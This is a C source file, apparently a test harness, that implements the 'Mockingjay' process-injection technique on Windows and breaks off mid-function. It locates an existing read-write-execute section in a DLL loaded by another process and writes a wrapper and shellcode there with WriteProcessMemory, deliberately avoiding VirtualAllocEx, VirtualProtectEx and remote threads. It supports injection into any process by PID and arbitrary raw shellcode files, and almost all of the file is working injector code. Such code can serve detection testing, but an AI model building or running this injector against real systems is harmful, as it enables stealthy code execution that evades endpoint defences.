/*
 * Technique 19: Mockingjay (remote RWX-section shellcode)
 *
 *   OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ |
 *               PROCESS_QUERY_INFORMATION | SYNCHRONIZE)
 *   Enumerate target modules -> find loaded DLL (--dll, default msys-2.0.dll)
 *   ReadProcessMemory(PE headers) -> locate an existing RWX PE section
 *     (e.g. msys-2.0.dll .autoloa, characteristics 0xe0000020, mapped RWX)
 *   Resolve the normal-control-flow trigger inside that section: an msys
 *     autoload stub by name (--function, default GetForegroundWindow) or an
 *     explicit --rwx-offset
 *   VirtualQueryEx validates the range is committed MEM_IMAGE owned by the
 *     DLL and currently PAGE_EXECUTE_READWRITE (no VirtualAllocEx/VirtualProtect)
 *   ReadProcessMemory original bytes (backup)
 *   WriteProcessMemory a small PIC entry/return wrapper + payload into the
 *     existing RWX section (no allocation, no protection change, no thread)
 *   The target's normal control flow reaches the overwritten stub and runs it;
 *     the wrapper routes the return through a completion trampoline that
 *     increments a marker in the same RWX section
 *   Poll the completion marker via ReadProcessMemory; once set, restore the
 *     original bytes with WriteProcessMemory and verify by read-back
 *
 * The lab victim (--victim-mode msys) loads the DLL and calls the selected
 * autoload stub when it observes the patch. For a real target (--pid) the
 * process must already load the DLL and naturally execute the chosen stub.
 * No remote thread, APC, VirtualAllocEx or VirtualProtectEx is used.
 *
 * Test harness options:
 *   --pid <pid>           inject into an existing process instead of spawning a victim
 *   --payload <name>      embedded payload: print_message (default), create_temp_file, exit_error
 *   --shellcode <file>    inject raw shellcode from a file instead of an embedded payload
 *   --victim-wait <ms>    lifetime of the self-spawned victim process (default 20000)
 *   --timeout <ms>        wait for normal-flow execution completion (default 5000)
 *   --dll <name|path>     loaded DLL with an existing RWX section (default msys-2.0.dll)
 *   --section <name>      optional RWX PE section name (default: first suitable RWX section)
 *   --function <name>     msys autoload stub to overwrite/trigger (default GetForegroundWindow)
 *   --rwx-offset <n>      explicit offset into the RWX section; overrides --function
 *   --victim-mode <mode>  victim mode for --victim or spawned victim: msys (default)
 *   --keep-victim         leave a spawned victim running after the test
 *   --victim              internal mode: load --dll, exercise the trigger stub, sleep
 */

#define _WIN32_WINNT 0x0601

#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <wchar.h>
#include <stdint.h>
#include <stddef.h>

#include "embedded_shellcodes.h"
#include "embedded_fixture_dll.h"

#define DEFAULT_VICTIM_WAIT_MS 20000
#define DEFAULT_TIMEOUT_MS      5000
#define SETTLE_MS               150
#define POLL_MS                 10
#define MODULE_WAIT_MS          5000
#define MAX_SECTIONS            128
#define MAX_SECTION_SCAN        (16U * 1024U * 1024U)

#define DEFAULT_HOST_DLL L"msys-2.0.dll"
#define DEFAULT_FUNCTION "GetForegroundWindow"

/* msys-2.0.dll's .autoloa autoload stubs keep the function name at
 * stub_start + 0x2d.  The first instructions are a stable 16-byte pattern. */
#define AUTOLOAD_NAME_DELTA 0x2d
#define AUTOLOAD_PATTERN_LEN 16

/* Wrapper layout (all inside the selected existing RWX section):
 *   +0x00  prologue (22 bytes): save caller return address, replace [rsp]
 *          with the completion trampoline, fall through to payload
 *   +0x16  payload shellcode (sc_size bytes)
 *   completion trampoline (14 bytes): lock inc qword marker; jmp original ret
 *   save slot (8 bytes, aligned)
 *   completion counter (8 bytes, zero)
 */
#define WRAPPER_PROLOGUE_LEN   22
#define WRAPPER_COMPLETION_LEN 14

#define WRAPPER_FIRST_WRITE    8

typedef struct {
    const char    *name;
    const BYTE    *data;
    DWORD          size;
} Payload;

static const Payload EMBEDDED_PAYLOADS[] = {
    { "print_message",    embed_print_message,    embed_print_message_len    },
    { "create_temp_file", embed_create_temp_file, embed_create_temp_file_len },
    { "exit_error",       embed_exit_error,       embed_exit_error_len       },
};

static const BYTE AUTOLOAD_STUB_PATTERN[AUTOLOAD_PATTERN_LEN] = {
    0x48, 0x8b, 0x05, 0x1e, 0x00, 0x00, 0x00, 0xff, 0xe0,
    0x48, 0x8b, 0x05, 0x09, 0x00, 0x00, 0x00
};

typedef struct {
    uint64_t base;
    uint64_t size;
    WCHAR    path[MAX_PATH];
} ModuleInfo;

typedef struct {
    char     name[9];
    uint64_t rva;
    uint64_t vsize;
    uint64_t raw_size;
    DWORD    characteristics;
} PeSection;

typedef struct {
    uint64_t  section_count;
    PeSection sections[MAX_SECTIONS];
} RemotePeInfo;

typedef struct {
    DWORD  total;
    DWORD  shellcode_off;
    DWORD  completion_off;
    DWORD  save_off;
    DWORD  counter_off;
} WrapperLayout;

typedef struct {
    PeSection sec;
    DWORD     section_offset;
    uint64_t  patch_rva;
    uint64_t  patch_addr;
    const char *source;
} TargetLocation;

static const char *g_prog = "app.exe";

static void usage(void)
{
    fprintf(stderr,
        "usage: %s [--pid PID] [--payload print_message|create_temp_file|exit_error]\n"
        "       %*s [--shellcode FILE] [--victim-wait MS] [--timeout MS]\n"
        "       %*s [--dll NAME|PATH] [--section NAME] [--function NAME]\n"
        "       %*s [--rwx-offset OFFSET] [--victim-mode msys]\n"
        "       %*s [--fixture-dll] [--keep-victim] [--victim]\n"
        "\n"
        "mechanism:\n"
        "  Mockingjay remote RWX-section shellcode. The injector finds an already\n"
        "  loaded DLL (default msys-2.0.dll), parses its in-memory PE headers,\n"
        "  selects an existing RWX section (msys-2.0.dll .autoloa), validates the\n"
        "  mapped pages are committed MEM_IMAGE PAGE_EXECUTE_READWRITE owned by\n"
        "  the DLL, backs up the bytes, and writes a small PIC wrapper + payload\n"
        "  directly with WriteProcessMemory. There is no VirtualAllocEx,\n"
        "  VirtualProtectEx, APC or CreateRemoteThread: execution is triggered by\n"
        "  the target's normal control flow reaching the overwritten autoload stub\n"
        "  (--function, default GetForegroundWindow) or --rwx-offset. A completion\n"
        "  trampoline in the same RWX section increments a marker when the payload\n"
        "  returns; the injector polls that marker, then restores the original\n"
        "  bytes and verifies them by read-back.\n"
        "preconditions:\n"
        "  Same-user x64 running process that already has a DLL loaded with an\n"
        "  existing RWX section (for msys-2.0.dll, the .autoloa section,\n"
        "  characteristics 0xe0000020, mapped PAGE_EXECUTE_READWRITE). With\n"
        "  --pid the target must already load the DLL and naturally execute the\n"
        "  selected stub/offset while patched; --pid never loads the DLL. Access:\n"
        "  PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ |\n"
        "  PROCESS_QUERY_INFORMATION | SYNCHRONIZE. The lab victim\n"
        "  (--victim --victim-mode msys) loads --dll and calls the selected stub\n"
        "  once it observes the patch; that trigger is a test harness and a real\n"
        "  target must provide its own normal execution of the overwritten code.\n"
        "  For --pid verify with create_temp_file and check %%TEMP%%\\<pid>.txt.\n"
        "  --fixture-dll uses the embedded RWX-section test DLL even if msys is present.\n"
        "payloads:\n"
        "  print_message (default)  MutaGen-ICE on inherited stdout for a spawned\n"
        "                           victim (no programmatic stdout check for --pid)\n"
        "  create_temp_file         %%TEMP%%\\<target pid>.txt\n"
        "  exit_error               target exits with code 42 (self-spawned victims\n"
        "                           only; refused for --pid)\n"
        "  --shellcode FILE         arbitrary returning raw shellcode\n",
        g_prog, (int)strlen(g_prog), "",
        (int)strlen(g_prog), "",
        (int)strlen(g_prog), "",
        (int)strlen(g_prog), "");
}

static HANDLE duplicate_inheritable(HANDLE h)
{
    HANDLE dup = NULL;
    if (h == NULL || h == INVALID_HANDLE_VALUE) {
        return NULL;
    }
    if (!DuplicateHandle(GetCurrentProcess(), h, GetCurrentProcess(),
                         &dup, 0, TRUE, DUPLICATE_SAME_ACCESS)) {
        return NULL;
    }
    return dup;
}

static const WCHAR *wcs_basename(const WCHAR *path)
{
    const WCHAR *b1 = wcsrchr(path, L'\\');
    const WCHAR *b2 = wcsrchr(path, L'/');
    const WCHAR *base = path;
    if (b1 && b1 + 1 > base) {
        base = b1 + 1;
    }
    if (b2 && b2 + 1 > base) {
        base = b2 + 1;
    }
    return base;
}

static void narrow_to_wide(const char *src, WCHAR *dst, size_t dst_chars)
{
    if (dst_chars == 0) {
        return;
    }
    if (MultiByteToWideChar(CP_ACP, 0, src, -1, dst, (int)dst_chars) == 0) {
        dst[0] = 0;
    }
}

static int default_msys_available(void)
{
    WCHAR found[MAX_PATH];
    static const WCHAR *fallbacks[] = {
        L"C:\\Program Files\\Git\\usr\\bin\\msys-2.0.dll",
        L"C:\\Program Files\\Git\\mingw64\\bin\\msys-2.0.dll",
        L"C:\\msys64\\usr\\bin\\msys-2.0.dll",
        L"C:\\msys64\\mingw64\\bin\\msys-2.0.dll"
    };
    size_t i;

    if (SearchPathW(NULL, L"msys-2.0.dll", NULL, MAX_PATH, found, NULL) > 0) {
        return 1;
    }
    for (i = 0; i < sizeof(fallbacks) / sizeof(fallbacks[0]); i++) {
        DWORD attrs = GetFileAttributesW(fallbacks[i]);
        if (attrs != INVALID_FILE_ATTRIBUTES &&
            !(attrs & FILE_ATTRIBUTE_DIRECTORY)) {
            return 1;
        }
    }
    return 0;
}

static int extract_fixture_dll(WCHAR *path_out, size_t path_chars)
{
    WCHAR temp_dir[MAX_PATH + 1];
    DWORD n;
    HANDLE f;
    DWORD written = 0;

    n = GetTempPathW(MAX_PATH + 1, temp_dir);
    if (n == 0 || n > MAX_PATH) {
        fprintf(stderr, "[-] GetTempPathW failed while extracting fixture DLL "
                        "(error %lu)\n", GetLastError());
        return 0;
    }
    if (swprintf(path_out, path_chars, L"%lsprocinj19-fixture-%lu.dll",
                 temp_dir, (unsigned long)GetCurrentProcessId()) < 0) {
        fprintf(stderr, "[-] fixture DLL path too long\n");
        return 0;
    }
    DeleteFileW(path_out);
    f = CreateFileW(path_out, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS,
                    FILE_ATTRIBUTE_NORMAL, NULL);
    if (f == INVALID_HANDLE_VALUE) {
        fprintf(stderr, "[-] CreateFileW(fixture DLL '%ls') failed (error %lu)\n",
                path_out, GetLastError());
        return 0;
    }
    if (!WriteFile(f, embed_fixture_dll, (DWORD)embed_fixture_dll_len,
                   &written, NULL) ||
        written != (DWORD)embed_fixture_dll_len) {
        fprintf(stderr, "[-] WriteFile(fixture DLL) failed (error %lu)\n",
                GetLastError());
        CloseHandle(f);
        DeleteFileW(path_out);
        return 0;
    }
    FlushFileBuffers(f);
    CloseHandle(f);
    return 1;
}

static BOOL spawn_victim(DWORD wait_ms, const WCHAR *dll_spec,
                         const char *section_name, const char *function_name,
                         int has_offset, DWORD rwx_offset, PROCESS_INFORMATION *pi)
{
    WCHAR exe[MAX_PATH];
    WCHAR cmdline[2048];
    WCHAR function_w[256];
    WCHAR section_w[256];
    STARTUPINFOW si;
    HANDLE h_in  = NULL;
    HANDLE h_out = NULL;
    HANDLE h_err = NULL;
    BOOL use_std = FALSE;
    BOOL ok;
    int len;

    if (GetModuleFileNameW(NULL, exe, MAX_PATH) == 0) {
        fprintf(stderr, "[-] GetModuleFileNameW failed (error %lu)\n", GetLastError());
        return FALSE;
    }

    narrow_to_wide(function_name ? function_name : "", function_w,
                   sizeof(function_w) / sizeof(function_w[0]));
    narrow_to_wide(section_name ? section_name : "", section_w,
                   sizeof(section_w) / sizeof(section_w[0]));

    len = swprintf(cmdline, sizeof(cmdline) / sizeof(cmdline[0]),
                   L"\"%ls\" --victim --victim-mode msys --dll \"%ls\" "
                   L"--victim-wait %lu",
                   exe, dll_spec, (unsigned long)wait_ms);
    if (len < 0) {
        fprintf(stderr, "[-] victim command line too long\n");
        return FALSE;
    }
    if (section_w[0] != 0) {
        len = swprintf(cmdline + wcslen(cmdline),
                       sizeof(cmdline) / sizeof(cmdline[0]) - wcslen(cmdline),
                       L" --section \"%ls\"", section_w);
        if (len < 0) {
            fprintf(stderr, "[-] victim command line too long\n");
            return FALSE;
        }
    }
    if (has_offset) {
        len = swprintf(cmdline + wcslen(cmdline),
                       sizeof(cmdline) / sizeof(cmdline[0]) - wcslen(cmdline),
                       L" --rwx-offset 0x%lx", (unsigned long)rwx_offset);
        if (len < 0) {
            fprintf(stderr, "[-] victim command line too long\n");
            return FALSE;
        }
    } else if (function_w[0] != 0) {
        len = swprintf(cmdline + wcslen(cmdline),
                       sizeof(cmdline) / sizeof(cmdline[0]) - wcslen(cmdline),
                       L" --function \"%ls\"", function_w);
        if (len < 0) {
            fprintf(stderr, "[-] victim command line too long\n");
            return FALSE;
        }
    }

    h_in  = duplicate_inheritable(GetStdHandle(STD_INPUT_HANDLE));
    h_out = duplicate_inheritable(GetStdHandle(STD_OUTPUT_HANDLE));
    h_err = duplicate_inheritable(GetStdHandle(STD_ERROR_HANDLE));
    if (h_in != NULL && h_out != NULL && h_err != NULL) {
        use_std = TRUE;
    }

    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    if (use_std) {
        si.dwFlags    = STARTF_USESTDHANDLES;
        si.hStdInput  = h_in;
        si.hStdOutput = h_out;
        si.hStdError  = h_err;
    }

    ZeroMemory(pi, sizeof(*pi));
    ok = CreateProcessW(exe, cmdline, NULL, NULL, TRUE, 0, NULL, NULL, &si, pi);
    if (!ok) {
        fprintf(stderr, "[-] CreateProcessW failed (error %lu)\n", GetLastError());
    }

    if (h_in)  CloseHandle(h_in);
    if (h_out) CloseHandle(h_out);
    if (h_err) CloseHandle(h_err);

    return ok;
}

static int section_is_rwx(const PeSection *sec)
{
    return (sec->characteristics & 0xE0000000U) == 0xE0000000U;
}

static int find_autoload_stub(const BYTE *buf, SIZE_T size,
                              const char *function, DWORD *offset_out)
{
    SIZE_T name_len;
    SIZE_T i;

    if (!buf || !function || function[0] == '\0') {
        return 0;
    }
    name_len = strlen(function);
    if (name_len + 1 + AUTOLOAD_NAME_DELTA > size) {
        return 0;
    }
    for (i = AUTOLOAD_NAME_DELTA; i + name_len + 1 <= size; i++) {
        SIZE_T start;
        if (memcmp(buf + i, function, name_len) != 0) {
            continue;
        }
        if (buf[i + name_len] != 0) {
            continue;
        }
        start = i - AUTOLOAD_NAME_DELTA;
        if (start >= size || size - start < AUTOLOAD_PATTERN_LEN) {
            continue;
        }
        if (memcmp(buf + start, AUTOLOAD_STUB_PATTERN,
                   AUTOLOAD_PATTERN_LEN) == 0) {
            *offset_out = (DWORD)start;
            return 1;
        }
    }
    return 0;
}

static int parse_local_pe(BYTE *base, RemotePeInfo *out)
{
    IMAGE_DOS_HEADER *dos;
    IMAGE_NT_HEADERS64 *nt;
    IMAGE_SECTION_HEADER *secs;
    WORD i;

    ZeroMemory(out, sizeof(*out));
    dos = (IMAGE_DOS_HEADER *)(void *)base;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE || dos->e_lfanew <= 0 ||
        dos->e_lfanew > 0x10000) {
        return 0;
    }
    nt = (IMAGE_NT_HEADERS64 *)(void *)(base + (uint64_t)dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE ||
        nt->FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64 ||
        nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) {
        return 0;
    }
    if (nt->FileHeader.NumberOfSections == 0 ||
        nt->FileHeader.NumberOfSections > MAX_SECTIONS) {
        return 0;
    }
    secs = IMAGE_FIRST_SECTION(nt);
    out->section_count = nt->FileHeader.NumberOfSections;
    for (i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        PeSection *dst = &out->sections[i];
        memcpy(dst->name, secs[i].Name, 8);
        dst->name[8] = 0;
        dst->rva = secs[i].VirtualAddress;
        dst->vsize = secs[i].Misc.VirtualSize;
        if (dst->vsize == 0) {
            dst->vsize = secs[i].SizeOfRawData;
        }
        dst->raw_size = secs[i].SizeOfRawData;
        dst->characteristics = secs[i].Characteristics;
    }
    return 1;
}

static int find_local_trigger(BYTE *base, const char *section_name,
                              const char *function_name, int has_offset,
                              DWORD rwx_offset, BYTE **stub_out,
                              DWORD *offset_out, const char **source_out)
{
    RemotePeInfo pe;
    SIZE_T i;

    if (!parse_local_pe(base, &pe)) {
        fprintf(stderr, "[-] victim: host DLL is not a valid x64 PE image\n");
        return 0;
    }
    for (i = 0; i < (SIZE_T)pe.section_count; i++) {
        PeSection *sec = &pe.sections[i];
        BYTE *sec_ptr;
        if (!section_is_rwx(sec)) {
            continue;
        }
        if (section_name && section_name[0] != 0 &&
            strcmp(sec->name, section_name) != 0) {
            continue;
        }
        if (sec->vsize == 0 || sec->vsize > MAX_SECTION_SCAN) {
            continue;
        }
        sec_ptr = base + sec->rva;
        if (has_offset) {
            if ((uint64_t)rwx_offset + WRAPPER_PROLOGUE_LEN > sec->vsize) {
                continue;
            }
            *stub_out = sec_ptr + rwx_offset;
            *offset_out = rwx_offset;
            *source_out = "--rwx-offset";
            return 1;
        }
        {
            DWORD off = 0;
            if (find_autoload_stub(sec_ptr, (SIZE_T)sec->vsize,
                                   function_name, &off)) {
                *stub_out = sec_ptr + off;
                *offset_out = off;
                *source_out = "msys autoload stub";
                return 1;
            }
        }
    }
    fprintf(stderr, "[-] victim: no suitable RWX section/trigger stub found "
                    "(section=%s function=%s)\n",
            section_name && section_name[0] ? section_name : "*",
            has_offset ? "<offset>" : (function_name ? function_name : ""));
    return 0;
}

static HMODULE load_victim_dll(const WCHAR *dll_spec)
{
    HMODULE h = LoadLibraryW(dll_spec);
    if (h) {
        return h;
    }
    if (_wcsicmp(wcs_basename(dll_spec), L"msys-2.0.dll") == 0) {
        static const WCHAR *fallbacks[] = {
            L"C:\\Program Files\\Git\\usr\\bin\\msys-2.0.dll",
            L"C:\\Program Files\\Git\\mingw64\\bin\\msys-2.0.dll",
            L"C:\\msys64\\usr\\bin\\msys-2.0.dll",
            L"C:\\msys64\\mingw64\\bin\\msys-2.0.dll"
        };
        size_t i;
        for (i = 0; i < sizeof(fallbacks) / sizeof(fallbacks[0]); i++) {
            h = LoadLibraryW(fallbacks[i]);
            if (h) {
                return h;
            }
        }
    }
    return NULL;
}

static int run_victim(DWORD wait_ms, const WCHAR *dll_spec,
                      const char *section_name, const char *function_name,
                      int has_offset, DWORD rwx_offset)
{
    HMODULE h_dll;
    BYTE *stub = NULL;
    DWORD stub_offset = 0;
    const char *trigger_source = NULL;
    BYTE orig_first[WRAPPER_FIRST_WRITE];
    HANDLE h_ready = NULL;
    WCHAR ready_name[64];
    ULONGLONG start;

    h_dll = load_victim_dll(dll_spec);
    if (!h_dll) {
        fprintf(stderr, "[-] victim LoadLibraryW(%ls) failed (error %lu)\n",
                dll_spec, GetLastError());
        return 1;
    }
    printf("[*] victim mode=msys: loaded host DLL %ls at %p\n",
           dll_spec, (void *)h_dll);
    fflush(stdout);

    if (!find_local_trigger((BYTE *)h_dll, section_name, function_name,
                            has_offset, rwx_offset, &stub, &stub_offset,
                            &trigger_source)) {
        return 1;
    }
    printf("[+] victim trigger stub @ %p (section offset 0x%lx, %s)\n",
           (void *)stub, (unsigned long)stub_offset, trigger_source);
    fflush(stdout);

    /* Exercise the original autoload stub once before signaling readiness so
     * the lab victim genuinely calls into the DLL's RWX section. Only the
     * default no-argument GetForegroundWindow stub has a known safe signature. */
    if (!has_offset && function_name &&
        strcmp(function_name, DEFAULT_FUNCTION) == 0) {
        typedef HWND (WINAPI *get_foreground_window_fn)(void);
        get_foreground_window_fn fn =
            (get_foreground_window_fn)(void *)stub;
        (void)fn();
    }

    memcpy(orig_first, stub, WRAPPER_FIRST_WRITE);

    /* Signal a per-PID event after the DLL is loaded and the trigger stub has
     * been resolved so the injector does not patch while the loader is busy. */
    swprintf(ready_name, sizeof(ready_name) / sizeof(ready_name[0]),
             L"Local\\procinj19-ready-%lu", (unsigned long)GetCurrentProcessId());
    h_ready = CreateEventW(NULL, TRUE, TRUE, ready_name);

    start = GetTickCount64();
    for (;;) {
        ULONGLONG elapsed = GetTickCount64() - start;
        volatile BYTE *code = (volatile BYTE *)stub;
        int patched = 0;
        int i;

        if (wait_ms != 0 && elapsed >= (ULONGLONG)wait_ms) {
            break;
        }
        for (i = 0; i < WRAPPER_FIRST_WRITE; i++) {
            if (code[i] != orig_first[i]) {
                patched = 1;
                break;
            }
        }
        if (patched) {
            /* The injector has written the wrapper + payload into the RWX
             * section. Call through the normal stub entry once; the payload
             * returns through the injector's completion trampoline. */
            typedef void (WINAPI *trigger_fn)(void);
            trigger_fn fn = (trigger_fn)(void *)stub;
            fn();
            /* Do not call again until the injector has restored the original
             * bytes (first 8 bytes written last). */
            while (GetTickCount64() - start < (ULONGLONG)wait_ms) {
                int restored = 1;
                for (i = 0; i < WRAPPER_FIRST_WRITE; i++) {
                    if (code[i] != orig_first[i]) {
                        restored = 0;
                        break;
                    }
                }
                if (restored) {
                    break;
                }
                Sleep(POLL_MS);
            }
        }
        if (wait_ms != 0 && (ULONGLONG)wait_ms - elapsed < 20) {
            Sleep((DWORD)((ULONGLONG)wait_ms - elapsed));
        } else {
            Sleep(20);
        }
    }
    if (h_ready) {
        CloseHandle(h_ready);
    }
    return 0;
}

static BYTE *read_file(const char *path, DWORD *size_out)
{
    FILE *f;
    long len;
    BYTE *buf;

    f = fopen(path, "rb");
    if (!f) {
        fprintf(stderr, "[-] cannot open shellcode file '%s'\n", path);
        return NULL;
    }
    if (fseek(f, 0, SEEK_END) != 0) {
        fclose(f);
        fprintf(stderr, "[-] fseek failed on '%s'\n", path);
        return NULL;
    }
    len = ftell(f);
    if (len <= 0) {
        fclose(f);
        fprintf(stderr, "[-] shellcode file '%s' is empty or unreadable\n", path);
        return NULL;
    }
    rewind(f);
    buf = (BYTE *)malloc((size_t)len);
    if (!buf) {
        fclose(f);
        fprintf(stderr, "[-] out of memory reading '%s'\n", path);
        return NULL;
    }
    if (fread(buf, 1, (size_t)len, f) != (size_t)len) {
        fclose(f);
        free(buf);
        fprintf(stderr, "[-] short read on '%s'\n", path);
        return NULL;
    }
    fclose(f);
    *size_out = (DWORD)len;
    return buf;
}

static int find_module(DWORD pid, const WCHAR *dll_name, ModuleInfo *out)
{
    HANDLE snap;
    MODULEENTRY32W me;
    const WCHAR *want = wcs_basename(dll_name);
    int found = 0;

    if (out) {
        ZeroMemory(out, sizeof(*out));
    }
    snap = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32, pid);
    if (snap == INVALID_HANDLE_VALUE) {
        return 0;
    }
    me.dwSize = sizeof(me);
    if (Module32FirstW(snap, &me)) {
        do {
            if (_wcsicmp(me.szModule, want) == 0) {
                if (out) {
                    out->base = (uint64_t)(uintptr_t)me.modBaseAddr;
                    out->size = (uint64_t)me.modBaseSize;
                    wcsncpy(out->path, me.szExePath, MAX_PATH - 1);
                    out->path[MAX_PATH - 1] = 0;
                }
                found = 1;
                break;
            }
        } while (Module32NextW(snap, &me));
    }
    CloseHandle(snap);
    return found;
}

static int wait_for_victim_ready(DWORD pid, HANDLE h_watch, DWORD wait_ms)
{
    WCHAR ready_name[64];
    ULONGLONG start = GetTickCount64();

    swprintf(ready_name, sizeof(ready_name) / sizeof(ready_name[0]),
             L"Local\\procinj19-ready-%lu", (unsigned long)pid);
    for (;;) {
        HANDLE h_ready = OpenEventW(SYNCHRONIZE, FALSE, ready_name);
        if (h_ready) {
            DWORD r = WaitForSingleObject(h_ready, wait_ms);
            CloseHandle(h_ready);
            return r == WAIT_OBJECT_0;
        }
        if (h_watch && WaitForSingleObject(h_watch, 0) == WAIT_OBJECT_0) {
            return 0;
        }
        if ((DWORD)(GetTickCount64() - start) >= wait_ms) {
            return 0;
        }
        Sleep(POLL_MS);
    }
}

static int wait_for_module(DWORD pid, HANDLE h_watch, const WCHAR *dll_name,
                           ModuleInfo *out, DWORD wait_ms)
{
    ULONGLONG start = GetTickCount64();
    for (;;) {
        if (find_module(pid, dll_name, out)) {
            return 1;
        }
        if (h_watch && WaitForSingleObject(h_watch, 0) == WAIT_OBJECT_0) {
            return 0;
        }
        if ((DWORD)(GetTickCount64() - start) >= wait_ms) {
            return 0;
        }
        Sleep(POLL_MS);
    }
}

static int read_remote(HANDLE h_proc, uint64_t addr, void *buf, SIZE_T size)
{
    SIZE_T got = 0;
    if (!ReadProcessMemory(h_proc, (LPCVOID)(uintptr_t)addr, buf, size, &got) ||
        got != size) {
        return 0;
    }
    return 1;
}

static int write_remote(HANDLE h_proc, uint64_t addr, const void *buf, SIZE_T size)
{
    SIZE_T put = 0;
    if (!WriteProcessMemory(h_proc, (LPVOID)(uintptr_t)addr, buf, size, &put) ||
        put != size) {
        return 0;
    }
    return 1;
}

/* Write the first 8 bytes last so the lab victim (and any conservative
 * observer) only observes the activation/restoration after the rest of the
 * RWX region has been written. */
static int write_remote_split(HANDLE h_proc, uint64_t addr,
                              const BYTE *buf, SIZE_T size)
{
    if (size <= WRAPPER_FIRST_WRITE) {
        return write_remote(h_proc, addr, buf, size);
    }
    if (!write_remote(h_proc, addr + WRAPPER_FIRST_WRITE,
                      buf + WRAPPER_FIRST_WRITE,
                      size - WRAPPER_FIRST_WRITE)) {
        return 0;
    }
    return write_remote(h_proc, addr, buf, WRAPPER_FIRST_WRITE);
}

static void put_u32(BYTE *p, uint32_t v)
{
    p[0] = (BYTE)(v & 0xFF);
    p[1] = (BYTE)((v >> 8) & 0xFF);
    p[2] = (BYTE)((v >> 16) & 0xFF);
    p[3] = (BYTE)((v >> 24) & 0xFF);
}

static int compute_wrapper_layout(DWORD sc_size, WrapperLayout *out)
{
    uint64_t completion = (uint64_t)WRAPPER_PROLOGUE_LEN + (uint64_t)sc_size;
    uint64_t save = (completion + WRAPPER_COMPLETION_LEN + 7ULL) & ~7ULL;
    uint64_t counter = save + 8ULL;
    uint64_t total = counter + 8ULL;

    if (total > 0x7FFFFFFFULL) {
        return 0;
    }
    ZeroMemory(out, sizeof(*out));
    out->total = (DWORD)total;
    out->shellcode_off = WRAPPER_PROLOGUE_LEN;
    out->completion_off = (DWORD)completion;
    out->save_off = (DWORD)save;
    out->counter_off = (DWORD)counter;
    return 1;
}

static void build_wrapper(BYTE *buf, const WrapperLayout *layout,
                          const BYTE *sc, DWORD sc_size)
{
    DWORD c = layout->completion_off;
    uint32_t disp;

    ZeroMemory(buf, layout->total);

    /* mov rax, [rsp] : save caller return address */
    buf[0] = 0x48;
    buf[1] = 0x8b;
    buf[2] = 0x04;
    buf[3] = 0x24;

    /* mov [rip + save_slot], rax */
    buf[4] = 0x48;
    buf[5] = 0x89;
    buf[6] = 0x05;
    disp = (uint32_t)(layout->save_off - 11U);
    put_u32(buf + 7, disp);

    /* lea rax, [rip + completion_trampoline] */
    buf[11] = 0x48;
    buf[12] = 0x8d;
    buf[13] = 0x05;
    disp = (uint32_t)(c - 18U);
    put_u32(buf + 14, disp);

    /* mov [rsp], rax : shellcode returns into completion trampoline */
    buf[18] = 0x48;
    buf[19] = 0x89;
    buf[20] = 0x04;
    buf[21] = 0x24;

    memcpy(buf + layout->shellcode_off, sc, sc_size);

    /* lock inc qword ptr [rip + counter] */
    buf[c + 0] = 0xf0;
    buf[c + 1] = 0x48;
    buf[c + 2] = 0xff;
    buf[c + 3] = 0x05;
    disp = (uint32_t)(layout->counter_off - (c + 8U));
    put_u32(buf + c + 4, disp);

    /* jmp qword ptr [rip + save_slot] */
    buf[c + 8] = 0xff;
    buf[c + 9] = 0x25;
    disp = (uint32_t)(layout->save_off - (c + 14U));
    put_u32(buf + c + 10, disp);
}

static int parse_remote_pe(HANDLE h_proc, uint64_t base, RemotePeInfo *out)
{
    IMAGE_DOS_HEADER dos;
    IMAGE_NT_HEADERS64 nt;
    IMAGE_SECTION_HEADER secs[MAX_SECTIONS];
    uint64_t sec_table;
    WORD i;

    ZeroMemory(out, sizeof(*out));

    if (!read_remote(h_proc, base, &dos, sizeof(dos))) {
        fprintf(stderr, "[-] ReadProcessMemory(DOS header) failed at 0x%llx (error %lu)\n",
                (unsigned long long)base, GetLastError());
        return 0;
    }
    if (dos.e_magic != IMAGE_DOS_SIGNATURE || dos.e_lfanew <= 0 ||
        dos.e_lfanew > 0x10000) {
        fprintf(stderr, "[-] invalid DOS header in target module @ 0x%llx\n",
                (unsigned long long)base);
        return 0;
    }
    if (!read_remote(h_proc, base + (uint64_t)dos.e_lfanew, &nt, sizeof(nt))) {
        fprintf(stderr, "[-] ReadProcessMemory(NT headers) failed (error %lu)\n",
                GetLastError());
        return 0;
    }
    if (nt.Signature != IMAGE_NT_SIGNATURE ||
        nt.FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64 ||
        nt.OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) {
        fprintf(stderr, "[-] target module is not an x64 PE image\n");
        return 0;
    }
    if (nt.FileHeader.NumberOfSections == 0 ||
        nt.FileHeader.NumberOfSections > MAX_SECTIONS) {
        fprintf(stderr, "[-] unsupported PE section count %u\n",
                (unsigned)nt.FileHeader.NumberOfSections);
        return 0;
    }

    sec_table = base + (uint64_t)dos.e_lfanew + sizeof(DWORD) +
                sizeof(IMAGE_FILE_HEADER) +
                (uint64_t)nt.FileHeader.SizeOfOptionalHeader;
    if (!read_remote(h_proc, sec_table, secs,
                     (SIZE_T)nt.FileHeader.NumberOfSections * sizeof(secs[0]))) {
        fprintf(stderr, "[-] ReadProcessMemory(section table) failed (error %lu)\n",
                GetLastError());
        return 0;
    }

    out->section_count = nt.FileHeader.NumberOfSections;
    for (i = 0; i < nt.FileHeader.NumberOfSections; i++) {
        PeSection *dst = &out->sections[i];
        memcpy(dst->name, secs[i].Name, 8);
        dst->name[8] = 0;
        dst->rva = secs[i].VirtualAddress;
        dst->vsize = secs[i].Misc.VirtualSize;
        if (dst->vsize == 0) {
            dst->vsize = secs[i].SizeOfRawData;
        }
        dst->raw_size = secs[i].SizeOfRawData;
        dst->characteristics = secs[i].Characteristics;
    }
    return 1;
}

static int validate_rwx_image_range(HANDLE h_proc, uint64_t module_base,
